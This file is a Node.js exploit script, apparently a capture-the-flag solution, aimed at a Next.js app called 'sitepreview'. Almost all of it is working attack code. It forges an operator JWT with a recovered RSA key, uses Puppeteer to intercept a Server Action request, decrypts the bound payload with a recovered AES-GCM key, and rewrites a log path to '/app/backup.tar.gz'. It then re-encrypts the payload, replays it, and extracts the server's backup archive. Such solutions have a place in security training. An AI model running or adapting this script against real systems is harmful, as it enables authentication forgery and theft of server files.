import { chmod, mkdir, readFile, writeFile } from 'node:fs/promises';
import { readFileSync } from 'node:fs';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import puppeteer from 'puppeteer-core';

const workspaceDir = path.dirname(fileURLToPath(import.meta.url));
const secretDir = path.join(workspaceDir, '.ctf-secrets');
const origin = process.env.APP_ORIGIN || 'http://localhost:13000';
const privateKeyPath = process.env.OPERATOR_PRIVATE_KEY || path.join(secretDir, 'operator-private.pem');

function b64url(value) {
  return Buffer.from(value).toString('base64url');
}

function operatorToken() {
  const header = b64url(JSON.stringify({ alg: 'RS256', typ: 'JWT' }));
  const payload = b64url(JSON.stringify({ role: 'operator', iss: 'sitepreview', aud: 'sitepreview' }));
  const signingInput = `${header}.${payload}`;
  const signature = crypto.sign('RSA-SHA256', Buffer.from(signingInput), readFileSync(privateKeyPath)).toString('base64url');
  return `${signingInput}.${signature}`;
}

function tryDecryptBound(value, key) {
  const encoded = Buffer.from(value, 'base64');
  const tagLength = 16;
  for (const ivLength of [16, 12]) {
    if (encoded.length <= ivLength + tagLength) continue;
    try {
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, encoded.subarray(0, ivLength));
      decipher.setAuthTag(encoded.subarray(-tagLength));
      return Buffer.concat([
        decipher.update(encoded.subarray(ivLength, -tagLength)),
        decipher.final(),
      ]);
    } catch {
      // Try the other common GCM IV length.
    }
  }
  return null;
}

function decryptBound(value, keys, actionId) {
  for (const key of keys) {
    const plain = tryDecryptBound(value, key);
    if (!plain) continue;
    const prefix = Buffer.from(actionId);
    if (plain.subarray(0, prefix.length).equals(prefix)) return plain;
  }
  throw new Error('could not decrypt bound action payload with the recovered manifest-key candidates');
}

function encryptBound(plain, key) {
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipheriv('aes-256-gcm', key, iv);
  const ciphertext = Buffer.concat([cipher.update(plain), cipher.final()]);
  return Buffer.concat([iv, ciphertext, cipher.getAuthTag()]).toString('base64');
}

function parseMultipart(body, boundary) {
  const escapedBoundary = boundary.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const match = body.match(new RegExp(`name="1"\\r?\\n\\r?\\n([\\s\\S]*?)\\r?\\n--${escapedBoundary}`));
  if (!match) throw new Error('bound action field not found');
  return match[1];
}

function parseMultipartField(body, boundary, name) {
  const escapedBoundary = boundary.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const escapedName = name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return body.match(new RegExp(`name="${escapedName}"\\r?\\n\\r?\\n([\\s\\S]*?)\\r?\\n--${escapedBoundary}`))?.[1];
}

function extractArchive(responseText) {
  const candidates = [];
  const pattern = /"data"\s*:\s*\[([0-9,\s]+)\]/g;
  for (const match of responseText.matchAll(pattern)) {
    const bytes = Buffer.from(JSON.parse(`[${match[1]}]`));
    if (bytes.length >= 2 && bytes[0] === 0x1f && bytes[1] === 0x8b) candidates.push(bytes);
  }
  if (!candidates.length) throw new Error('gzip Buffer was not found in Server Action response');
  return candidates.sort((a, b) => b.length - a.length)[0];
}

function forgeActionRequest(captured, keys) {
  const boundary = captured.headers['content-type'].match(/boundary=([^;]+)/)?.[1];
  if (!boundary) throw new Error('multipart boundary not found');
  const originalBound = parseMultipart(captured.body, boundary);
  if (process.env.DEBUG_FIELDS) {
    console.log(JSON.stringify({
      field0: parseMultipartField(captured.body, boundary, '0'),
      boundLength: originalBound.length,
      boundDecodedLength: Buffer.from(originalBound, 'base64').length,
      boundNonBase64: (originalBound.match(/[^A-Za-z0-9+/=_-]/g) || []).length,
      boundNonBase64Codes: [...originalBound].filter(char => !/[A-Za-z0-9+/=_-]/.test(char)).map(char => char.charCodeAt(0)),
      boundPadding: originalBound.slice(-4),
    }));
  }
  const plain = decryptBound(originalBound, keys, captured.headers['next-action']);
  if (process.env.PASSTHROUGH) return { body: captured.body, plainLength: plain.length };
  const originalPath = Buffer.from('/app/log/capture.log');
  if (!plain.includes(originalPath)) throw new Error('expected captured log path was not found');
  const offset = plain.indexOf(originalPath);
  const replacement = process.env.REENCRYPT_ONLY
    ? originalPath
    : Buffer.from('/app/backup.tar.gz');
  const rebound = Buffer.concat([
    plain.subarray(0, offset),
    replacement,
    plain.subarray(offset + originalPath.length),
  ]);
  const workingKey = keys.find(key => {
    const candidate = tryDecryptBound(originalBound, key);
    return candidate && candidate.subarray(0, captured.headers['next-action'].length).toString() === captured.headers['next-action'];
  });
  if (!workingKey) throw new Error('working manifest key was not retained');
  return {
    body: captured.body.replace(originalBound, JSON.stringify(encryptBound(rebound, workingKey))),
    plainLength: plain.length,
    key: workingKey,
  };
}

const savedKey = (await readFile(path.join(secretDir, 'server-action-key.b64'), 'utf8')).trim();
if (!/^[A-Za-z0-9+/]{43}=?$/.test(savedKey)) throw new Error('saved Server Action key is malformed');
const manifestKey = Buffer.from(savedKey, 'base64');
if (manifestKey.length !== 32) throw new Error('saved Server Action key has an invalid length');
const manifestKeys = [manifestKey];

const browser = await puppeteer.launch({
  executablePath: '/usr/sbin/chromium',
  headless: 'new',
  args: ['--no-sandbox', '--disable-dev-shm-usage'],
});
const page = await browser.newPage();
const token = operatorToken();
await page.setCookie({ name: 'token', value: token, url: origin });

let captured;
await page.setRequestInterception(true);
page.on('request', request => {
  void (async () => {
    if (request.method() !== 'POST' || !request.headers()['next-action']) {
      await request.continue();
      return;
    }
    captured = {
      url: request.url(),
      headers: request.headers(),
      body: request.postData() || '',
    };
    await request.continue();
  })().catch(async error => {
    console.error(error instanceof Error ? error.message : String(error));
    try { await request.abort(); } catch {}
  });
});

await page.goto(`${origin}/settings`, { waitUntil: 'networkidle2' });
const clicked = await page.evaluate(() => {
  const button = [...document.querySelectorAll('sp-button')]
    .find(element => /^(Show log|Refresh log)$/i.test(element.textContent.trim()));
  if (!button) return false;
  button.click();
  return true;
});
if (!clicked) throw new Error('Show log button not found');
await new Promise(resolve => setTimeout(resolve, 2500));
if (!captured) throw new Error('server action request was not captured');
const forgedInfo = forgeActionRequest(captured, manifestKeys);
if (process.env.SAVE_MATERIAL) {
  await mkdir(secretDir, { recursive: true, mode: 0o700 });
  const secretFiles = [
    ['operator-token.jwt', `${token}\n`],
    ['server-action-key.b64', `${forgedInfo.key.toString('base64')}\n`],
    ['operator-private.pem', await readFile(privateKeyPath)],
  ];
  for (const [name, contents] of secretFiles) {
    const filePath = path.join(secretDir, name);
    await writeFile(filePath, contents, { mode: 0o600 });
    await chmod(filePath, 0o600);
  }
  await chmod(secretDir, 0o700);
}

const actionHeaders = {};
for (const name of ['accept', 'content-type', 'next-action', 'next-router-state-tree', 'next-url', 'rsc']) {
  if (captured.headers[name]) actionHeaders[name] = captured.headers[name];
}
const result = await page.evaluate(async ({ url, headers, body }) => {
  const response = await fetch(url, {
    method: 'POST',
    headers,
    body,
    credentials: 'include',
    cache: 'no-store',
    referrer: `${location.origin}/settings`,
  });
  return { status: response.status, text: await response.text() };
}, { url: captured.url, headers: actionHeaders, body: forgedInfo.body });
if (result.status !== 200) {
  const diagnostic = result.text.replace(/\s+/g, ' ').slice(0, 600);
  throw new Error(`forged Server Action returned HTTP ${result.status}: ${diagnostic}`);
}
const archive = extractArchive(result.text);

const outputArchive = path.join(workspaceDir, 'output', 'backup.tar.gz');
const outputDir = path.join(workspaceDir, 'backup-extracted');
await mkdir(path.dirname(outputArchive), { recursive: true });
await writeFile(outputArchive, archive);
const listing = spawnSync('tar', ['-tzf', outputArchive], { encoding: 'utf8' });
if (listing.status !== 0) throw new Error(`saved archive failed tar validation: ${listing.stderr}`);
const entries = listing.stdout.split(/\r?\n/).filter(Boolean);
const unsafe = entries.filter(entry => entry.startsWith('/') || entry.split('/').includes('..'));
if (unsafe.length) throw new Error('refusing to extract archive with unsafe paths');
await mkdir(outputDir, { recursive: true });
const extracted = spawnSync('tar', [
  '-xzf', outputArchive,
  '-C', outputDir,
  '--no-same-owner',
  '--no-same-permissions',
], { encoding: 'utf8' });
if (extracted.status !== 0) throw new Error(`archive extraction failed: ${extracted.stderr}`);

console.log(JSON.stringify({
  httpStatus: result.status,
  archivePath: outputArchive,
  archiveBytes: archive.length,
  extractedPath: outputDir,
  entryCount: entries.length,
}));

await browser.close();
